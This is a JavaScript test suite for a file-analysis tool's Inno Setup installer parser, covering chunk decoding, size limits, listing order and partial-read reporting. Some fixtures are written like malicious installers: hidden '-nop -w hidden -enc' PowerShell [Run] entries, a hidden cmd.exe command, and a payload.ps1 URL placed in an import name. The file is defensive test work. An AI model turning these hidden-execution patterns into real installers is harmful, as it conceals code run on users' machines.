    s.entries.files.push({ s: { DestName: '{app}\\b' + k + '.bin' }, f: { LocationEntry: 2 * k + 1 } });
  }
  await withLimits({ INNER_MAX_FILE_BYTES: 64 * 1024, DECODE_MAX_WINDOW: 8 * 1024 * 1024 }, async () => {
    const f = await analyse(B.build(L, s).bytes);
    const m = inno(f);
    const pay = m[0].owner;
    for (let k = 0; k < K; k++) {
      const a = m.find(e => e.path === '{app}/a' + k + '.txt');
      assert.equal(Buffer.from(await a.read()).toString(), 'file A of chunk ' + k);
      // The B file of each chunk is over the per-file cap: never read, so
      // its chunk's end is never reached; its decoder is let go all the
      // same when the next chunk is read.
      assert.ok(pay.runs.size <= 1, k + ': ' + pay.runs.size + ' decoders kept');
      for (const r of pay.runs.values()) assert.ok(ctx.Codecs.footprint(r.s, null) < 1024 * 1024 + 300 * 1024, String(ctx.Codecs.footprint(r.s, null)));
    }
    assert.ok(InnoInstaller._live.length <= 1);
  });
});

test('each file is read as its own location says; locations of one chunk that disagree are said once', async () => {
  const real = Buffer.from('PAYLOAD-MARKER-B '.repeat(12));
  const decoy = Buffer.from('DCOY');
  const s = spec(ID6);
  s.chunks = [{ method: 'zlib', data: Buffer.concat([decoy, real]) }];
  s.entries.files = [
    { s: { DestName: '{tmp}\\decoy.txt' }, f: { LocationEntry: 0 } },
    { s: { DestName: '{app}\\real.txt' }, f: { LocationEntry: 1 } },
  ];
  s.locations = [
    { chunk: 0, sub: 0, size: 4, flags: [], sha: B.sha1(decoy) },
    { chunk: 0, sub: 4, size: real.length, flags: ['ChunkCompressed'], sha: B.sha1(real) },
  ];
  const db = new ctx.CodecBudget();
  const f = await analyse(B.build(L, s).bytes, { _decodeBudget: db });
  assert.equal(named(f, /disagree about the chunks/).length, 1);
  assert.equal(named(f, /disagree about the chunks/)[0].severity, 'medium');
  const m = inno(f);
  const r = m.find(e => e.path === '{app}/real.txt');
  assert.equal(Buffer.from(await r.read()).toString(), real.toString());
  assert.equal(named(f, /does not match the checksum|cut short/).length, 0, JSON.stringify(rows(f)));
  // Read one way, then the other, then the first again: each read starts
  // the chunk again, and each is charged.
  const d = m.find(e => e.path === '{tmp}/decoy.txt');
  await d.read();
  const used = db.used;
  const r2 = m.find(e => e.path === '{app}/real.txt');
  r2.owner.last = null;
  await r2.read();
  assert.ok(db.used > used, used + ' → ' + db.used);
});

test('each kind of entry keeps within its own allowance: [Run] is listed whole after [Registry] runs out, and what was not kept is said', async () => {
  const s = spec(ID7);
  s.entries.registry = Array.from({ length: 300 }, (_, i) => ({ s: { Subkey: 'Software\\Example', ValueName: 'v' + i, ValueData: 'd'.repeat(2048) }, f: { RootKey: 0x80000002, Typ: 'rtString' } }));
  s.entries.run = [{ s: { Name: '{sys}\\cmd.exe', Parameters: '/c echo RUN-AFTER-KEEP' }, f: { ShowCmd: 0 } }];
  const f = await withLimits({ INNO_ENTRY_CHARS: 64 * 1024 }, () => analyse(B.build(L, s).bytes));
  const text = await listingOf(f);
  assert.match(text, /\[Run\]\nFilename: "\{sys\}\\cmd\.exe"; Parameters: "\/c echo RUN-AFTER-KEEP"; ShowCmd: hidden/);
  const row = named(f, /entries are listed only in part/);
  assert.equal(row.length, 1);
  assert.equal(row[0].severity, 'info');
  assert.match(row[0].why, /^\[Registry\] [\d,]+ of 300 entries/);
  assert.match(text, /; [\d,]+ of its 300 entries are not listed \(entry \d+, entry \d+, entry \d+, …\): past the 65,536 characters Loupe keeps of \[Registry\]/);
  const reg = f.exeInfo.inno.entries.registry;
  assert.ok(reg.lost > 0);
  assert.ok(reg.rows.some(x => x._notKept));
  const t = ReportFacts.collect(f).groups.find(x => x.key === 'inno.registry');
  assert.ok(Array.from(t.rows).some(x => /^\(not kept/.test(x[0])));
  const run = f.exeInfo.inno.entries.run.rows[0];
  assert.equal(run.Name, '{sys}\\cmd.exe');
  assert.equal(run.Parameters, '/c echo RUN-AFTER-KEEP');
  // One value larger than what its kind keeps is not kept; the entries
  // after it are.
  const s2 = spec(ID7);
  s2.entries.run = [{ s: { Name: 'x.exe', Parameters: 'p'.repeat(80 * 1024) } }, { s: { Name: 'y.exe', Parameters: 'after the big one' } }];
  const g = await withLimits({ INNO_ENTRY_CHARS: 64 * 1024 }, () => analyse(B.build(L, s2).bytes));
  assert.match(await listingOf(g), /Filename: "y\.exe"; Parameters: "after the big one"/);
  assert.match(named(g, /entries are listed only in part/)[0].why, /\[Run\] 1 of 2 entries/);
  // The cheapest entries (no values at all) spend an allowance as well:
  // each is a line, and past it they are said.
  const s3 = spec(ID7);
  s3.entries.dirs = Array.from({ length: 2000 }, () => ({ s: {} }));
  const h = await withLimits({ INNO_ENTRY_CHARS: 64 * 1024 }, () => analyse(B.build(L, s3).bytes));
  assert.match(named(h, /entries are listed only in part/)[0].why, /\[Dirs\] [\d,]+ of 2,000 entries/);
  assert.match(await listingOf(h), /\[Run\]\nFilename: "\{tmp\}\\c\.dat"/);
});

test('a value is whole in the listing; the facts cut it with its length', async () => {
  const s = spec(ID7);
  const enc = 'VwByAGkAdABlAC0ATwB1AHQAcAB1AHQAIAAnAGgAZQBsAGwAbwAnAA==';
  s.entries.run = [{ s: { Name: 'powershell.exe', Parameters: ' '.repeat(2100) + '-nop -w hidden -enc ' + enc }, f: { ShowCmd: 0 } }];
  const f = await analyse(B.build(L, s).bytes);
  const text = await listingOf(f);
  assert.ok(text.includes('Parameters: "' + ' '.repeat(2100) + '-nop -w hidden -enc ' + enc + '"'));
  const p = f.exeInfo.inno.entries.run.rows[0].Parameters;
  assert.ok(p.length < 2100);
  assert.match(p, /…⟨2,176 characters⟩$/);
  assert.equal(named(f, /listed only in part/).length, 0);
});

test('the listing puts what the installer runs and changes before what it lists in bulk; a listing cut for the scan is a row', async () => {
  const s = spec(ID7);
  s.entries.messages = Array.from({ length: 200 }, (_, i) => ({ s: { Name: 'm' + i, Value: 'v'.repeat(2000) }, f: { LangIndex: 0 } }));
  s.entries.run = [{ s: { Name: 'powershell.exe', Parameters: '-nop -w hidden -enc ZQBjAGgAbwA=' }, f: { ShowCmd: 0 } }];
  const f = await withLimits({ INNER_TEXT_BYTES: 64 * 1024 }, () => analyse(B.build(L, s).bytes));
  const whole = inno(f).find(e => e.innoScript).text();
  const at = (re) => whole.search(re);
  const order = [/\n\[Setup\]\n/, /\n\[Run\]\n/, /\n\[Registry\]\n/, /\n\[Code\]\n/, /\n\[Files\]\n/, /\n\[Languages\]\n/, /\n\[CustomMessages\]\n/].map(at);
  assert.ok(order.every((v, i) => v > 0 && (i === 0 || v > order[i - 1])), String(order));
  const text = await listingOf(f);
  assert.match(text, /Parameters: "-nop -w hidden -enc ZQBjAGgAbwA="/);
  assert.match(text, /function "INITIALIZESETUP"/);
  const row = named(f, /listing is longer than the contents scan analyses/);
  assert.equal(row.length, 1);
  assert.equal(row[0].severity, 'info');
});

test('the wizard images, the licence and information texts and each language\'s messages are files inside, each named by its bytes', async () => {
  const bmp = Buffer.concat([Buffer.from('BM'), RANGE(300, 9)]);
  const png = Buffer.concat([Buffer.from('\x89PNG\r\n\x1a\n', 'latin1'), RANGE(200, 10)]);
  const blob = RANGE(5000, 11);
  for (const [id, k] of [[ID7, 0], [ID6, 0], ['Inno Setup Setup Data (5.4.2)', 0]]) {
    const s = spec(id, { layoutIndex: k });
    const sets = lay(id, k).ver >= 0x06070000 ? 6 : lay(id, k).ver >= 0x06060000 ? 4 : lay(id, k).ver >= 0x05060000 ? 2 : 0;
    s.images = sets ? [[bmp, png], [blob]].concat(Array.from({ length: sets - 2 }, () => [])) : [[bmp], [blob]];
    s.header.ansi = { LicenseText: Buffer.from('{\\rtf1 licence}'), InfoBeforeText: Buffer.from('read me first') };
    s.entries.languages[0].a = { Data: Buffer.from('Inno Setup Messages (6.5.0) (u) messages'), LicenseText: Buffer.from('a licence in english') };
    const f = await analyse(B.build(L, s).bytes);
    const label = id;
    const m = inno(f);
    const want = {
      '[Inno Setup licence].rtf': Buffer.from('{\\rtf1 licence}'),
      '[Inno Setup information before].txt': Buffer.from('read me first'),
      '[Inno Setup language 1 messages].bin': Buffer.from('Inno Setup Messages (6.5.0) (u) messages'),
      '[Inno Setup language 1 licence].txt': Buffer.from('a licence in english'),
      '[Inno Setup wizard image 1].bmp': bmp,
      '[Inno Setup small wizard image 1].bin': blob,
    };
    if (sets) want['[Inno Setup wizard image 2].png'] = png;
    for (const [path, bytes] of Object.entries(want)) {
      const e = m.find(x => x.path === path);
      assert.ok(e, label + ': ' + path + ' in ' + m.map(x => x.path).join(', '));
      assert.equal(sha(Buffer.from(await e.read())), sha(bytes), label + ': ' + path);
    }
    assert.equal(wrapper(f).unpacked, 'yes', label + ': ' + wrapper(f).why);
    assert.deepEqual(rows(f, 'medium'), [], label);
  }
  // Past BLOB_FILES pieces, the rest are counted and said.
  const s = spec(ID7);
  s.entries.languages = Array.from({ length: 1030 }, (_, i) => ({ s: { Name: 'l' + i }, a: { LicenseText: Buffer.from('L') } }));
  const f = await analyse(B.build(L, s).bytes);
  assert.equal(inno(f).filter(e => /^\[Inno Setup language/.test(e.path)).length, 1024);
  assert.match(named(f, /setup data is listed only in part/)[0].why, /^6 more texts, messages or images \(6 bytes\)/);
});

test('decoded bytes of a chunk that no file names are said before anything is decoded', async () => {
  const a = Buffer.from('file A..'), b = Buffer.from('file B..');
  const s = spec(ID7);
  s.chunks = [{ method: 'zlib', data: Buffer.concat([Buffer.alloc(50, 7), a, RANGE(4096, 5), b]) }];
  s.entries.files = [{ s: { DestName: '{app}\\a.txt' }, f: { LocationEntry: 0 } }, { s: { DestName: '{app}\\b.txt' }, f: { LocationEntry: 1 } }];
  s.locations = [{ chunk: 0, sub: 50, size: 8, flags: ['ChunkCompressed'], sha: B.sha(a) }, { chunk: 0, sub: 50 + 8 + 4096, size: 8, flags: ['ChunkCompressed'], sha: B.sha(b) }];
  const f = await analyse(B.build(L, s).bytes);
  const row = named(f, /file locations leave bytes of their chunks that no file names/);
  assert.equal(row.length, 1, JSON.stringify(rows(f)));
  assert.equal(row[0].severity, 'medium');
  assert.match(row[0].why, /^its file locations place the files of their chunk so that 4,146 bytes in 2 places lie before or between them \(the first: bytes 0 to 50 /);
});

test('the row for bytes no file names says what the locations say, as theirs: never bytes decoded that no decoder gave', async () => {
  // A chunk of 200 bytes, a location placing its second file at 2^50.
  const data = RANGE(200, 31);
  const s = spec(ID7);
  s.chunks = [{ method: 'zlib', data }];
  s.entries.files = [{ s: { DestName: '{app}\\a.bin' }, f: { LocationEntry: 0 } }, { s: { DestName: '{app}\\b.bin' }, f: { LocationEntry: 1 } }];
  s.locations = [{ chunk: 0, sub: 0, size: 8, flags: ['ChunkCompressed'], sha: B.sha(data.subarray(0, 8)) },
    { chunk: 0, sub: 2 ** 50, size: 8, flags: ['ChunkCompressed'], sha: B.sha(data.subarray(8, 16)) }];
  const f = await analyse(B.build(L, s).bytes);
  const row = named(f, /file locations leave bytes of their chunks that no file names/);
  assert.equal(row.length, 1, JSON.stringify(rows(f)));
  assert.equal(row[0].severity, 'medium');
  assert.doesNotMatch(row[0].why, /decoded bytes/);
  assert.match(row[0].why, /^its file locations place the files of their chunk so that 1,125,899,906,842,616 bytes in 1 place lie before or between them \(the first: bytes 8 to 1,125,899,906,842,624 of what the chunk at byte [\d,]+ decodes to, by its locations\); this is what the locations say: nothing was decoded for it$/);
  // The file the location puts there does not come out, and says why.
  const b = (await readAll(inno(f).filter(e => e.path === '{app}/b.bin')))[0];
  assert.ok(b.error && b.why, JSON.stringify(b));
});

test('when the file locations were not read, nothing is said of the locations the entries name', async () => {
  const s = spec(ID7);
  s.block2Opts = { badChunk: 0 };
  const f = await analyse(B.build(L, s).bytes);
  assert.equal(named(f, /file locations were not read/).length, 1);
  assert.equal(named(f, /name locations it does not have/).length, 0);
});

test('invisible and direction characters are shown by their code; [Run] writes its program as Filename', async () => {
  const s = spec(ID7);
  const chars = ['\u061C', '\u200B', '\u200C', '\u2060', '\u2064', '\u2066', '\u2069', '\uFEFF', '\u00AD', '\u180E', '\uDB40\uDC41', '\uD800'];
  s.entries.run = [{ s: { Name: 'a' + chars.join('b') + 'c.exe' }, f: { ShowCmd: 1 } }];
  const f = await analyse(B.build(L, s).bytes);
  const text = await listingOf(f);
  const line = text.split('\n').find(l => l.startsWith('Filename: '));
  assert.equal(line, 'Filename: "a⟨U+061C⟩b⟨U+200B⟩b⟨U+200C⟩b⟨U+2060⟩b⟨U+2064⟩b⟨U+2066⟩b⟨U+2069⟩b⟨U+FEFF⟩b⟨U+00AD⟩b⟨U+180E⟩b⟨U+E0041⟩b⟨U+D800⟩c.exe"');
});


// ── A read that does not pass on everything it read claims nothing ────────
// Every stop that leaves part of what the setup data holds unlisted or
// unanalysed makes the read partial, as a lost [Files] entry does: the
// reader's claims are dropped, the program's listing keeps the payload as
// it is without the reader (its rating of high-entropy bytes stands), and
// the wrapper says "partly". The rows keep their severities.
const NOISE = RANGE(64 * 1024, 21);
function noisy(over) {
  const s = spec(ID7);
  s.chunks.push({ method: 'stored', data: NOISE });
  s.locations.push({ chunk: 2, sub: 0, size: NOISE.length, flags: [], sha: B.sha(NOISE) });
  s.entries.files.push({ s: { DestName: '{app}\\noise.bin' }, f: { LocationEntry: 3 } });
  if (over) over(s);
  return s;
}
const overlayRated = (f) => /high-entropy overlay/i.test(JSON.stringify([f.externalRefs || [], f.riskReasons || []]));
// What the reader's claims took out of the program's listing (exe-contents.js
// sets it when it takes them).
const taken = (f) => Array.from(f.exeInfo.inno.taken || []).reduce((n, r) => n + r[1] - r[0], 0);

test('a read that does not pass on everything it read claims nothing: the payload stays in the program\'s listing, rated as without the reader', async () => {
  const sound = await analyse(B.build(L, noisy()).bytes);
  assert.equal(wrapper(sound).unpacked, 'yes', wrapper(sound).why);
  assert.equal(sound.exeInfo.inno.unread, 0);
  assert.ok(taken(sound) > NOISE.length);
  assert.ok(!overlayRated(sound));
  // A script function that runs into a byte no instruction starts with.
  const junk = B.ifps({ procs: [{ code: Buffer.concat([B.op.push(B.op.ustr(0, 'x')), Buffer.from([0xEE]), B.op.ret()]), name: 'INITIALIZESETUP' }] });
  // A script of 2 M one-byte instructions, for a clock already spent.
  const long = B.ifps({ procs: [{ code: Buffer.concat([Buffer.alloc(2 * 1024 * 1024, 4), B.op.ret()]), name: 'INITIALIZESETUP' }] });
  // Another load's script walks have had the clock.
  const spent = () => { const d = new ctx.CodecBudget(); d.scripts = { all: 0, files: 0, inno: 1e9 }; return { _decodeBudget: d }; };
  // [what stops, the installer, limits, budgets, its row, the row's
  // severity, whether the noise is most of the payload (its rating then
  // shows)].
  const cases = [
    ['the listing file cut for the scan', noisy((s) => { s.entries.registry = Array.from({ length: 6 }, (_, i) => ({ s: { Subkey: 'Software\\Example\\' + 'k'.repeat(1000) + i, ValueName: 'v' }, f: { RootKey: 0x80000002, Typ: 'rtString' } })); }),
      { INNER_TEXT_BYTES: 4096 }, null, /listing is longer than the contents scan analyses/, 'info', true],
    ['the script walk at its allowance', noisy((s) => { s.code = B.ifps({ procs: [{ code: Buffer.concat(Array.from({ length: 4 }, (_, i) => B.op.push(B.op.ustr(0, i + 'y'.repeat(2000)))).concat([B.op.ret()])), name: 'F' }] }); }),
      { INNO_SCRIPT_CHARS: 4096 }, null, /Pascal script is listed only in part/, 'info', true],
    ['the script walk at a byte no instruction starts with', noisy((s) => { s.code = junk; }), {}, null, /Pascal script is listed only in part/, 'medium', true],
    ['the script walk out of the load\'s clock', noisy((s) => { s.code = long; }), {}, spent, /Pascal script is listed only in part/, 'info', false],
    ['entries of another kind than [Files] not kept', noisy((s) => { s.entries.registry = Array.from({ length: 4 }, (_, i) => ({ s: { Subkey: 'Software\\Example', ValueName: 'v' + i, ValueData: 'd'.repeat(2048) }, f: { RootKey: 0x80000002, Typ: 'rtString' } })); }),
      { INNO_ENTRY_CHARS: 4096 }, null, /entries are listed only in part/, 'info', true],
    ['texts, messages and images past the pieces listed', noisy((s) => { s.entries.languages = Array.from({ length: 1030 }, (_, i) => ({ s: { Name: 'l' + i }, a: { LicenseText: Buffer.from('L') } })); }),
      {}, null, /setup data is listed only in part/, 'info', false],
  ];
  for (const [label, s, lim, budgets, re, sev, rated] of cases) {
    const f = await withLimits(lim, () => analyse(B.build(L, s).bytes, budgets ? budgets() : undefined));
    const row = named(f, re);
    assert.equal(row.length, 1, label + ': ' + JSON.stringify(rows(f)));
    assert.equal(row[0].severity, sev, label);
    assert.equal(wrapper(f).unpacked, 'partly', label + ': ' + wrapper(f).why);
    assert.ok(f.exeInfo.inno.unread > NOISE.length, label + ': ' + f.exeInfo.inno.unread);
    assert.equal(taken(f), 0, label + ': nothing taken out of the program\'s listing');
    if (rated) assert.ok(overlayRated(f), label + ': the payload is rated as the program\'s listing rates it (entropy ' + f.metadata['Overlay Entropy'] + ')');
    // Its files are listed and read all the same.
    const n = (await readAll(inno(f).filter(e => e.path === '{app}/noise.bin')))[0];
    assert.equal(sha(n.bytes), sha(NOISE), label);
  }
});

test('a listed file over the per-file cap makes the read partial: its chunk\'s end is never checked, so nothing is claimed', async () => {
  // A file of the zlib chunk whose location declares more than the
  // per-file cap: neither the reader nor the contents scan reads it, so
  // its chunk is never decoded to its end.
  const cap = ctx.PARSER_LIMITS.INNER_MAX_FILE_BYTES;
  const withBig = (size) => noisy((s) => {
    s.locations.push({ chunk: 0, sub: s.files.a.length + s.files.b.length, size, flags: ['ChunkCompressed'], sha: B.sha(Buffer.alloc(0)) });
    s.entries.files.push({ s: { DestName: '{app}\\big.bin' }, f: { LocationEntry: 4 } });
  });
  // At the cap, the file is read (and found cut short then): the read is
  // whole when the installer is read.
  const at = await analyse(B.build(L, withBig(cap)).bytes);
  assert.equal(wrapper(at).unpacked, 'yes', wrapper(at).why);
  assert.ok(taken(at) > NOISE.length);
  const f = await analyse(B.build(L, withBig(cap + 1)).bytes);
  assert.equal(wrapper(f).unpacked, 'partly', wrapper(f).why);
  assert.match(wrapper(f).why, /1 file over the 32 MiB Loupe reads of one file: its chunk is not decoded to the end, and the bytes after it are not checked/);
  assert.equal(taken(f), 0, 'nothing taken out of the program\'s listing');
  assert.ok(f.exeInfo.inno.unread > NOISE.length, String(f.exeInfo.inno.unread));
  assert.ok(overlayRated(f), 'the payload is rated as the program\'s listing rates it');
  // Its files are listed and read all the same; the big one is refused
  // for its size.
  const got = await readAll(inno(f).filter(e => /^\{app\}\/(noise|big)\.bin$/.test(e.path)));
  assert.equal(sha(got.find(x => x.path === '{app}/noise.bin').bytes), sha(NOISE));
  assert.equal(got.find(x => x.path === '{app}/big.bin').why, 'size');
});

// ── What the listing does not list of the script's declarations is counted,
// not kept ─────────────────────────────────────────────────────────────────
test('declarations past the walk\'s allowance are counted, not kept one by one: what the walk makes does not grow with them', () => {
  // A compiled script of one type carrying N attributes of a one-byte name
  // and no fields (9 bytes each), then 4 bytes no declaration covers.
  const u32 = (v) => { const b = Buffer.alloc(4); b.writeUInt32LE(v >>> 0); return b; };
  const script = (n, tail) => {
    const one = Buffer.concat([u32(1), Buffer.from('A'), u32(0)]);
    const b = Buffer.alloc(28 + 1 + 4 + one.length * n);
    Buffer.concat([u32(0x53504649), u32(23), u32(1), u32(0), u32(0), u32(0), u32(0)]).copy(b, 0);
    b[28] = 28;
    b.writeUInt32LE(n, 29);
    for (let i = 0, p = 33; i < n; i++, p += one.length) one.copy(b, p);
    return Buffer.concat([b, tail || u32(0)]);
  };
  // Arrays the walk fills, counted in the reader's own realm.
  // (Its array literals' prototype: the sandbox's `Array` is the host's.)
  const proto = Object.getPrototypeOf(require('node:vm').runInContext('[]', ctx));
  const push = proto.push;
  const walk = (code) => {
    let n = 0;
    proto.push = function () { n++; return push.apply(this, arguments); };
    try { return { r: InnoInstaller.ifps(new Uint8Array(code), { deadline: Date.now() + 60000, chars: 1024 }), pushes: n }; } finally { proto.push = push; }
  };
  const small = walk(script(2000)), big = walk(script(200000));
  for (const [w, n] of [[small, 2000], [big, 200000]]) {
    assert.equal(w.r.ok, true);
    assert.equal(w.r.full, true);
    // Every name not listed, counted: one byte each, and the 4 bytes past
    // the declarations.
    const listed = (w.r.text().match(/\nattribute /g) || []).length;
    assert.ok(listed > 0 && listed < 200, String(listed));
    assert.equal(w.r.notListed.bytes, n - listed + 4);
  }
  assert.ok(big.pushes - small.pushes < 100, 'the walk made ' + small.pushes + ' then ' + big.pushes + ' entries');
  // A function whose code lies over the declarations not listed: their
  // bytes are never counted past the script's own.
  const over = script(2000);
  over.writeUInt32LE(1, 12);
  const fn = Buffer.concat([Buffer.from([0]), u32(40), u32(over.length - 40 - 4)]);
  const hostile = Buffer.concat([over.subarray(0, over.length - 4), fn, Buffer.from([9])]);
  const h = InnoInstaller.ifps(new Uint8Array(hostile), { deadline: Date.now() + 60000, chars: 1024 });
  assert.ok(h.notListed.bytes <= hostile.length, h.notListed.bytes + ' of ' + hostile.length);
  assert.ok(h.notListed.bytes >= 2000 - 200, String(h.notListed.bytes));
});

// ── Every name and string of the script is in the listing, in no form a
// sweep reads as something else ───────────────────────────────────────────
test('an import\'s name in the script is listed beside its declaration; its function and DLL are two values, never joined by "@"', async () => {
  const url = 'https://example.invalid/hidden-in-the-import-name/payload.ps1';
  const code = B.ifps({ procs: [
    { ext: true, name: url, decl: Buffer.from('dll:user32.dll\0MessageBoxW\0\x03\x00\x00', 'latin1') },
    { ext: true, name: '', decl: Buffer.from('dll:kernel32.dll\0CloseHandle\0\x03\x00\x00', 'latin1') },
    { code: Buffer.concat([B.op.call(0), B.op.call(1), B.op.ret()]), name: 'INITIALIZESETUP' },
  ] });
  const f = await analyse(B.build(L, spec(ID7, { over: { code } })).bytes);
  const text = await listingOf(f);
  assert.match(text, /\nexternal "https:\/\/example\.invalid\/hidden-in-the-import-name\/payload\.ps1" = "MessageBoxW" from "user32\.dll" stdcall;\n/);
  assert.match(text, /\nexternal "CloseHandle" from "kernel32\.dll" stdcall;\n/);
  assert.match(text, /\n {2}call external "https:\/\/example\.invalid\/hidden-in-the-import-name\/payload\.ps1" = "MessageBoxW" from "user32\.dll"\n {2}call external "CloseHandle" from "kernel32\.dll"\n/);
  // Of the listing's own words, nothing reads as an e-mail address.
  assert.doesNotMatch(text, /[\w.]@[\w-]+\.dll/i);
  assert.equal(wrapper(f).unpacked, 'yes', wrapper(f).why);
  const imp = ReportFacts.collect(f).groups.find(x => x.key === 'inno.imports');
  assert.deepEqual(Array.from(imp.rows, r => Array.from(r)), [['MessageBoxW', 'user32.dll'], ['CloseHandle', 'kernel32.dll']]);
});

test('a name or string of the script past the walk\'s allowance is counted as not listed: imports, declarations and functions alike', () => {
  const name = 'N'.repeat(200);
  const code = B.ifps({
    types: [{ t: 28, export: 'T'.repeat(3000) }],
    procs: [
      { ext: true, name, decl: Buffer.from('dll:' + 'd'.repeat(200) + '.dll\0' + 'F'.repeat(200) + '\0\x03\x00\x00', 'latin1') },
      { code: B.op.ret(), name: 'G'.repeat(200), decl: 'z'.repeat(100) },
    ],
  });
  // The allowance: the listing's head, and not the exported type's name.
  const r = InnoInstaller.ifps(code, { deadline: Date.now() + 5000, chars: 1024 });
  assert.equal(r.full, true);
  assert.equal(r.ok, true);
  const text = r.text();
  for (const s of ['T'.repeat(3000), name, 'F'.repeat(200), 'G'.repeat(200), 'z'.repeat(100)]) assert.ok(!text.includes(s), s.slice(0, 4));
  // Every one of them counted: the type's name, the import's name, DLL and
  // function, the function's name and declaration, its code.
  assert.ok(r.notListed.bytes >= 3000 + 200 + 204 + 200 + 200 + 100 + 1, String(r.notListed.bytes));
  // An allowance that holds the declarations but not the import's line.
  const r2 = InnoInstaller.ifps(code, { deadline: Date.now() + 5000, chars: 3600 });
  assert.ok(r2.text().includes('T'.repeat(3000)));
  assert.ok(!r2.text().includes(name));
  assert.ok(r2.notListed.bytes >= 200 + 204 + 200 + 200 + 100 + 1, String(r2.notListed.bytes));
});

// ── What the setup data carries comes after the installer's files ─────────
test('the setup data\'s texts, messages and images come after the installer\'s own files in the order the scan reads them', async () => {
  const s = spec(ID7);
  s.images = [Array.from({ length: 40 }, (_, i) => Buffer.from([i])), [], [], [], [], []];
  s.header.ansi = { LicenseText: Buffer.from('a licence') };
  const f = await analyse(B.build(L, s).bytes);
  const paths = Array.from(inno(f), e => e.path);
  const at = (p) => paths.indexOf(p);
  assert.deepEqual(paths.slice(0, 6), ['[Inno Setup script].iss', '[Inno Setup program].exe', '{tmp}/_isetup/_iszlib.dll', '{app}/a.txt', '{app}/bin/b.exe', '{tmp}/c.dat']);
  assert.ok(at('[Inno Setup licence].txt') > at('{tmp}/c.dat'));
  assert.ok(at('[Inno Setup wizard image 40].bin') > at('{tmp}/c.dat'));
  assert.equal(paths.length, 6 + 1 + 40);
  // The scan reads them in this order: one rank for all, the list's order
  // within it.
  assert.equal(new Set(inno(f).filter(e => !e.innoScript).map(e => e.rank)).size, 1);
});
